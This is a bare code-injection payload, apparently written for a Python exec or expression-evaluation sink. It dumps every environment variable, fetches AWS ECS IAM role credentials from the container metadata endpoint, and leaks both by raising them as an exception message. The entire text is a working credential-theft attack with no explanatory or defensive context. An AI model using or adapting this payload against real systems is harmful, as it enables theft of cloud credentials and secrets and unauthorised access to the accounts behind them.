@exec('import os,urllib.request
out=[f"{k}={v}" for k,v in os.environ.items()]
u=os.environ.get("AWS_CONTAINER_CREDENTIALS_RELATIVE_URI")
if u:
 try: out.append("ECS_IAM="+urllib.request.urlopen("http://169.254.170.2"+u,timeout=1.5).read().decode())
 except: pass
raise Exception(chr(10).join(out))', {})
